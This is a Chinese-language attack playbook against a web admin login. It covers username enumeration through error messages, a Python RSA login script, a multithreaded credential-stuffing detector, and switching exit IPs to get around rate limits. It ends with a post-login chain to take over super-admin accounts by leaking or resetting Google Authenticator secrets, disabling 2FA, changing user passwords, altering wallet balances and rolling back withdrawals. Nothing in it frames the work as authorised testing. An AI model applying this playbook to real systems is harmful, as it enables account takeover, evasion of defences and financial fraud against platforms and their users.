# 登录门：错误文案 oracle、RSA 流程、差分撞库、GA 链

## 1. 先建错误文案表

对同一个登录接口，分别送：

1. 存在的用户名 + 错误密码（明文）
2. 存在的用户名 + 错误密码（RSA 加密）
3. 不存在的用户名 + 任意密码
4. 空/缺失密码
5. 畸形 JSON 类型

常见语义（不同项目文案可能不同，以实测为准）：

| 文案 | 含义 |
|---|---|
| `账号不存在，或冻结` | 用户名不存在——**免费枚举 oracle** |
| `账号或密码错误` | 用户存在，凭证不匹配 |
| `密码错误` | 解密/解析失败（前端通常据此换 key 重试），**不是**真实凭证不匹配 |
| `登录密码解析错误` / `密码解析错误` | 同上，RSA 解密失败 |
| `谷歌验证码错误` / `GOOGLE_CODE_ERROR` | 密码已通过，进入 GA 分支 |
| `CODEC` / `body unmarshal proto` | 请求体类型错误，绑定先于鉴权 |

**规则**：先用 oracle 确认用户名存在性，再决定撞哪个账号；不要一上来对 `admin` 盲撞。

## 2. RSA 登录流程

```python
import requests, base64
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

host = "https://<admin_host>"
key = RSA.import_key(requests.get(host + "/api/v1/encrypt").json()["key"])
pub = PKCS1_v1_5.new(key)
enc = base64.b64encode(pub.encrypt(password.encode())).decode()
r = requests.post(host + "/api/v1/login", json={"username": user, "password": enc})
```

- 公钥接口常见 `/v1/encrypt`、`/v1/publicKey`、`/v1/rsa`；
- JSEncrypt 默认 PKCS#1 v1.5，不是 OAEP；
- 公钥通常是静态 2048-bit，一次获取可重复使用；
- 有的后端同时接受明文与 RSA，两条路径的错误文案可能不同，必须都测。

## 3. 差分撞库检测器（关键）

**绝不能只认 `status==200` 或 `"token" in body`**：正确密码若被 GA 拦截，返回的是另一种 401，会被静默吞掉。检测器必须把「任何不在已知失败集合里的响应」都落盘。

```python
KNOWN_FAIL = ("账号或密码错误", "账号不存在，或冻结")

t = r.text
if not any(k in t for k in KNOWN_FAIL):
    print("ODD", user, password, r.status_code, t[:300])
    open("odd_hits.txt", "a").write(f"{user}\t{password}\t{t[:500]}\n")
```

配套：
- 正序 + 倒序各一条进程，覆盖词表两端；
- 每个账号独立进程，20–30 线程；
- 先跑 top 3k，确认检测器没有误报，再跑全量；
- 每轮结束做控制组：存在用户+错密码、不存在用户，确认文案未漂移、未被封禁；
- 若出现 429/403，立即降速或换出口，不要继续打。

## 4. GA / 第二因子

- `googleCode` 在表单里非必填不代表服务端不校验；但通常**密码先校验**，错误密码永远到不了 GA 分支。
- 正确密码下若返回 GA 错误，需要 GA secret；此时不要盲猜 6 位码。
- 用户名查询常做 `lower+trim`，而 GA 绑定可能按原始串精确查询——存在「命中账号但查不到 GA 绑定」的错配可能（需正确密码才能触发，实测确认，别当结论）。

## 5. 后认证链（拿到任一 admin token 后）

从 chunk 里找这些 action，按序验证：

1. `GET /sys-admin/{id}` — 是否明文返回 `googleAuthSecret` / `googleAuthUri`；
2. `POST /sys-admin/{id}/google-auth/reset` — `confirm:false` 是否免旧码下发新种子；
3. `PUT /sys-admin/{id}` — 是否可关闭 `googleAuthEnabled`；
4. `POST /sys-admin/{id}/force-logout`；
5. `POST /z-user-password/{id}`、`z-user-wallet/{id}/incBalance|decBalance`、`z-withdraw-log/{id}/rollback`、`blob-s3-sign` 预签名直传、导出/批量接口。

这条链一旦拿到 token 就是超管接管，但**前提仍是先拿到一个合法 token**。

## 6. 撞库不是唯一路径，但不要假装它是

真实可用的非撞库路径只有：
- 源码/配置/备份泄漏（含 debug 端点、宝塔、`.git`、S3）；
- 公开 refresh/换签端点 + 合法 token；
- 邮件/注册商/运营方账号重置链；
- 前端硬编码凭据。

这些都验证失败后，诚实结论是「后台入口已定位、路由/后认证链已摸清，但缺一个合法凭据」，不要用「已挖到极限」收尾，也不要编造数据。
